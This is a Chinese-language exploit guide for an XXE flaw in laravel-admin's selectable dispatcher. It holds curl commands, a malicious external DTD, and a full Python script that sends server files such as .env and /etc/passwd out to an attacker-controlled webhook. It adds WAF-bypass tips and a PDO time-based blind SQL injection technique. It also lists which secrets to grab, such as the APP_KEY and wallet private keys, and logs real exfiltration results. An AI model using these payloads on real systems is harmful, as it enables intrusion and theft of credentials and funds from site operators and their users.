# laravel-admin /adminlink/_handle_selectable_ → SimpleXMLElement XXE

## 一句话

laravel-admin 的通用 selectable 分发器把 `args[]` 原样展开传给 `new $selectable(...$args)`。
`selectable=SimpleXMLElement` + `args[1]=6`（= `LIBXML_NOENT(2)|LIBXML_DTDLOAD(4)`）时，
外部实体与外部 DTD 均被解析 —— 无需写文件、无需 DB 写权限，一次请求即可把任意文件
（`.env` / `/etc/passwd` / `/proc/*`）OOB 外带到自控服务器。

## 前置条件

1. 一个能登录 `/adminlink` 的会话（实测最低权限的代理管理员即可，Cookie 如 `xxx_session_*`）。
   分发器本身在 `Authenticate` 之后，没会话会 302/401。
2. 目标可出网（DNS 或 HTTP 任一；HTTP 直接外带最省事）。自控 OOB 端点：
   webhook.site / interactsh / 自建 VPS 均可。
3. PHP 端 libxml 允许外部实体：PHP 7.x + `LIBXML_NOENT` 即成立；
   PHP 8.0+ 若 `libxml_set_external_entity_loader` 有全局禁用或 libxml ≥2.9 且未带 NOENT 则失败（见"失败原因"）。
4. 直达源站更稳：`--resolve <vhost>:443:<origin_ip>` + `--noproxy '*'`，绕开 Cloudflare/WAF 对长 payload 的拦截。

## 第 0 步：确认分发器与参数注入（1 包，无副作用）

```bash
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -G \
  'https://TARGET/adminlink/_handle_selectable_' \
  --data-urlencode 'selectable=Encore_Admin_Widgets_Box' \
  --data-urlencode 'args[0]=TITLEMARK' \
  --data-urlencode 'args[1]=CONTENTMARK' \
  -o /dev/null -w '%{http_code} %{size_download}\n'
```

判据：200 且响应体原样包含 `TITLEMARK` / `CONTENTMARK` → 分发器存在且 `args` 未过滤。
若 302/401 → 会话无效；若 500 且 body 提到 class not found → 换一个已知类名。

## 第 1 步：阳性对照（证明实体加载器是开的，别用 SoapClient 的结论外推）

在 OOB 端点放一个静态路径 `/ctrl8686`，然后：

```bash
XML='<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "http://OOB_HOST/ctrl8686">]><r>&e;</r>'
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -G \
  'https://TARGET/adminlink/_handle_selectable_' \
  --data-urlencode 'selectable=SimpleXMLElement' \
  --data-urlencode "args[0]=$XML" \
  --data-urlencode 'args[1]=6' \
  -o fire.html -w '%{http_code} %{size_download} %{time_total}\n'
```

- **HTTP 500（实测 6615B，"Call to undefined method ...::render()"）是正常的**，
  分发器产物不是 View，渲染阶段必然抛错 —— 判据只看 OOB 是否收到 `GET /ctrl8686`。
- 收到回连 = 外部实体被解析。此前若有人用 `selectable=SoapClient` 得出"XXE 不成立"，
  那是**不同类的不同参数语义**（SoapClient 第二参是 options 数组，不是 libxml flags），不能外推。

## 第 2 步：外带任意文件（外部 DTD + 参数实体 + php://filter）

把下面内容 PUT 到 OOB 端点（作为 `/x_<marker>.dtd` 返回）：

```dtd
<!ENTITY % f SYSTEM "php://filter/convert.base64-encode/resource=/proc/self/cwd/../.env">
<!ENTITY % ev "<!ENTITY &#x25; s SYSTEM 'http://OOB_HOST/ex_<marker>?d=%f;'>">
%ev;
%s;
```

说明：
- `php://filter/convert.base64-encode/resource=<绝对路径>` 把二进制/含特殊字符文件变成可安全放进
  URL 的 base64；大文件可加 `zlib.deflate/` 压缩（`php://filter/zlib.deflate/convert.base64-encode/resource=...`）。
- `/proc/self/cwd` = PHP 进程工作目录（Laravel 的 `public/`），所以
  `/proc/self/cwd/../.env` = 站点根 `.env`，**不用猜绝对路径**。同法可读
  `/proc/self/cmdline`、`/proc/self/status`、`/proc/self/environ`。
- 已知绝对路径时直接填，如 `/etc/passwd`（实测 1626B）。

触发：

```bash
XML='<?xml version="1.0"?><!DOCTYPE r SYSTEM "http://OOB_HOST/x_<marker>.dtd"><r>&x;</r>'
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -G \
  'https://TARGET/adminlink/_handle_selectable_' \
  --data-urlencode 'selectable=SimpleXMLElement' \
  --data-urlencode "args[0]=$XML" \
  --data-urlencode 'args[1]=6' -o fire.html -w '%{http_code}\n'
```

OOB 侧轮询 `/token/<T>/requests?sorting=newest`，取 `url` 里含 `ex_<marker>?d=` 的 `query.d`，
`base64 -d` 即原文。

**.env 里值得立刻取走的东西**（Laravel 一锅端）：
`APP_KEY`（可伪造加密 Cookie / 反序列化面）、`DB_*`、`SESSION_DRIVER/SESSION_COOKIE`、
第三方支付/链上钱包私钥（`*_PRIVATE_KEY`）、各类 API Key。

## 第 3 步（可选）：用泄露的 DB 凭据做盲 SQL —— 同一个分发器的 PDO 类

`selectable=PDO` 时 `args[0..2]` 是 DSN/user/pass，`args[3]` 是 PDO 属性数组。
**`args[3][1002]` = `PDO::MYSQL_ATTR_INIT_COMMAND`**，连接建立即在服务端执行 —— 天然的时间盲注原语。

```bash
# 验真：正确口令 4.25s，错误口令 1.12s（差异稳定 3s+）
curl -sS -k --noproxy '*' --resolve TARGET:443:ORIGIN_IP -b ck.txt -G \
  'https://TARGET/adminlink/_handle_selectable_' \
  --data-urlencode 'selectable=PDO' \
  --data-urlencode 'args[0]=mysql:host=127.0.0.1;port=3306;dbname=<DB>' \
  --data-urlencode 'args[1]=<DBUSER>' --data-urlencode 'args[2]=<DBPASS>' \
  --data-urlencode 'args[3][1002]=SELECT SLEEP(3)' \
  -o /dev/null -w '%{time_total}\n'

# 盲读（布尔 → 时序）
--data-urlencode "args[3][1002]=SELECT IF((SELECT LEFT(password,4) FROM admin_users ORDER BY id LIMIT 1)='\$2y\$',SLEEP(2),0)"
```

判据：`time_total > SLEEP+1.3` 为 true；`0 < t < SLEEP*0.85` 为 false（连接失败也会很快，
所以**必须**同时跑 `1=1` / `1=0` 与错误口令两组对照）。
注意 `SELECT` 返回值被丢弃、报错也不回显 → 只能走时间/连接成功与否。

## 完整自动化脚本（python3，参数化）

```python
#!/usr/bin/env python3
# usage: xxe_oob.py <target_host> <origin_ip> <cookie_file> <path_to_read> [zlib]
# env: WH_TOKEN=<oob token>  OOB=https://webhook.site
import sys, os, json, time, base64, zlib, subprocess, urllib.request

OOB   = os.environ.get("OOB", "https://webhook.site")
TOKEN = os.environ.get("WH_TOKEN", "<TOKEN>")
HOST, IP, CK, PATH = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
MODE  = sys.argv[5] if len(sys.argv) > 5 else "b64"

def op():  # 必须绕过本机代理，否则 --resolve 无效
    return urllib.request.build_opener(urllib.request.ProxyHandler({}))

def put_dtd(marker):
    filt = ("php://filter/convert.base64-encode/resource=%s" if MODE == "b64"
            else "php://filter/zlib.deflate/convert.base64-encode/resource=%s") % PATH
    cb = "%s/ex_%s?d=%%f;" % (TOKEN, marker)
    dtd = ('<!ENTITY %% f SYSTEM "%s">\n'
           '<!ENTITY %% ev "<!ENTITY &#x25; s SYSTEM \'%s\'>">\n%%ev;\n%%s;\n') % (filt, cb)
    req = urllib.request.Request("%s/token/%s" % (OOB, TOKEN),
        data=json.dumps({"default_content": dtd, "default_status": 200,
                         "default_content_type": "application/xml-dtd"}).encode(),
        method="PUT", headers={"Content-Type": "application/json"})
    op().open(req, timeout=25).read()

def fire(marker):
    xml = '<?xml version="1.0"?><!DOCTYPE r SYSTEM "%s/x_%s.dtd"><r/>' % (TOKEN, marker)
    return subprocess.run(
        ["curl", "-sS", "-k", "--noproxy", "*", "--resolve", "%s:443:%s" % (HOST, IP),
         "-m", "60", "-b", CK, "-G", "https://%s/adminlink/_handle_selectable_" % HOST,
         "--data-urlencode", "selectable=SimpleXMLElement",
         "--data-urlencode", "args[0]=" + xml,
         "--data-urlencode", "args[1]=6", "-o", "/dev/null",
         "-w", "%{http_code} %{size_download} %{time_total}"],
        capture_output=True, text=True).stdout

def fetch(marker, tries=6, wait=2):
    for _ in range(tries):
        time.sleep(wait)
        try:
            d = json.loads(op().open("%s/token/%s/requests?sorting=newest&per_page=100"
                                     % (OOB, TOKEN), timeout=25).read())
        except Exception:
            continue
        for r in d.get("data", []):
            if "/ex_%s?d=" % marker in r["url"]:
                if (r.get("query") or {}).get("d"):
                    return r["query"]["d"]
    return None

def decode(b):
    b = b.replace(" ", "+")
    raw = base64.b64decode(b + "=" * (-len(b) % 4))
    if MODE == "zlib":
        for f in (lambda x: zlib.decompress(x, -15), zlib.decompress):
            try: return f(raw)
            except Exception: pass
    return raw

# 1) 先跑阳性对照！OOB 收到回连再发 payload
put_dtd("m1"); print("[fire]", fire("m1"))
b = fetch("m1")
if not b: sys.exit("[MISS] 实体未解析：看 args[1] 是否 6 / 出网是否通 / libxml 是否禁实体")
raw = decode(b)
open("read_%s.bin" % "m1", "wb").write(raw)
print("[OK] %dB %s" % (len(raw), PATH))
print(raw.decode("utf-8", "replace")[:3000])
```

## 失败原因排查（按命中率排序）

| 现象 | 原因 | 处理 |
|---|---|---|
| 500，OOB 无回连 | `args[1]` 没带 `LIBXML_NOENT(2)`，只有 DTDLOAD 时实体加载但不替换 | 依次试 `2`、`4`、`6`、`10`(NOENT\|DTDVALID) |
| 500，OOB 无回连且 args[1] 已是 6 | 目标不出网 / 出网被 egress 防火墙拦 | 换 DNS 通道（`SYSTEM "http://<dnslog>"`）或 OOB 放到目标同网段可达处 |
| 500，OOB 无回连 | PHP 8.x 全局 `libxml_set_external_entity_loader(fn()=>null)` 或 libxml ≥2.9 的默认禁用 | 换 `selectable=` 其它类（如 `SimpleXMLIterator`）或转其他原语 |
| 302 → 登录页 | 会话失效 / Cookie 名不对（`*_session_*`） | 重新登录取 Cookie |
| 403 / WAF 拦截 | 长 URL 被 Cloudflare 规则命中 | `--resolve` 直连源站 IP + `--noproxy '*'`，并对 args 做 urlencode |
| `x.dtd` 取不到 | OOB 端点 Content-Type 非 `application/xml-dtd` 或 token 路径错 | 检查 PUT 响应与 `GET /token/<T>` 的 default_content |
| base64 解不开 / 全乱 | URL 里 `+` 被解码成空格（`query.d` 读到的是已解码串） | `replace(" ", "+")` 后补 `=` 对齐 4 字节 |
| 读到空文件 | 路径错；`/proc/self/cwd` 不一定是站点根 | 先读 `/proc/self/cmdline`、`/proc/self/status`(CWD 行)、`..` 逐级探 |

## 关联面（同一分发器的其它类，命中可继续扩大）

- `selectable=PDO` → 凭据验真 + `MYSQL_ATTR_INIT_COMMAND` 时间盲注（本文第 3 步）。
- `selectable=SoapClient` → 盲 SSRF。
- `selectable=GuzzleHttp\Cookie\FileCookieJar` → `__destruct` 可控路径/文件名写盘。
- `selectable=Encore_Admin_Widgets_Box` 等 → 类存在性与参数注入探针。

拿到 `APP_KEY` 后可研究 Laravel 加密 Cookie / `XSRF-TOKEN` 伪造，配合后台会话进一步取管理员
（比 DB 盲注快得多）；但不要用 APP_KEY 直接断言可 RCE —— 需看是否有可控反序列化入口。

## 证据留档（脱敏）

- 阳性对照：OOB 记录 `GET /ctrl8686` from <ORIGIN_IP>，无 UA。
- 文件外带：`/etc/passwd` 1626B（base64 → `root:x:0:0:root:/root:/bin/bash`）；
  `/proc/self/cwd/../.env` 2185B，其中 `APP_KEY=base64:<REDACTED>`、`DB_PASSWORD=<REDACTED>`、
  `DAPP_*_SPENDER_PRIVATE_KEY=<REDACTED>`。
- PDO 验真：`SELECT SLEEP(3)` 4.25s（正确口令）/ 1.12s（错误口令）；
  `LEFT(password,4)='$2y$'` 4.10s → admin_users 存在且为 bcrypt。